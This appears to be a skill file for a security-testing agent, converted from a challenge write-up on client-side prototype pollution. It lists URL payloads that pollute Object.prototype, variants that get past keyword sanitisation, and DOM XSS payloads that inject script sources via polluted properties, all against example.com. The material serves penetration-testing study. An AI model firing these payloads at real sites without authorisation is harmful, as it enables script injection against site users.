---
id: challenge-prototype-pollution-in-client-side-a7ef24
name: prototype pollution in client side
description: Check if we can assign arbitrary property via URL. Try various ways. Open browser console, and type the following to check if our above property is assigned.
category: pwn
triggers: [prototype pollution in client side, general, unknown, prototype, pollution, client, side]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-fbfee18f77d3
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# prototype pollution in client side

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-fbfee18f77d3.json` (`TECH-3516ADE61C93D528`)
**Source validation:** `imported`

## When to use

- prototype pollution in client side
- general
- Unknown

## Steps

### 1. Investigation

Check if we can assign arbitrary property via URL. Try various ways. Open browser console, and type the following to check if our above property is assigned.

```bash
https://example.com/?__proto__[foo]=bar
https://example.com/?__proto__.foo=bar
https://example.com/?constructor.[prototype][foo]=bar
https://example.com/?constructor.prototype.foo=bar
# Bypass sanitization
https://example.com/?__pro__proto__to__[foo]=bar
https://example.com/?__pro__proto__to__.foo=bar
https://example.com/?constconstructorructor[prototype][foo]=bar
https://example.com/?constconstructorructor.prototype.foo=bar
https://example.com/?constconstructorructor[protoprototypetype][foo]=bar
https://example.com/?constconstructorructor.protoprototypetype.foo=bar
```

### 2. Investigation (command 2)

Check if we can assign arbitrary property via URL. Try various ways. Open browser console, and type the following to check if our above property is assigned.

```bash
Object.prototype.foo
constructor.prototype.foo

// the expected output: "bar"
```

### 3. DOM XSS

If our payload affects an HTML element after loading, we can inject DOM-based XSS as below. Assume the key name of the property is "source_url", whose value is loaded as "src" in a script element. What property name is defined might be found by investigating JavaScript code assigned in the website.

```bash
https://example.com/?__proto__[source_url]=data:,alert(1);
https://example.com/?__proto__[source_url]=data:,alert(1);
https://example.com/?__proto__[source_url]=alert(1)-
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
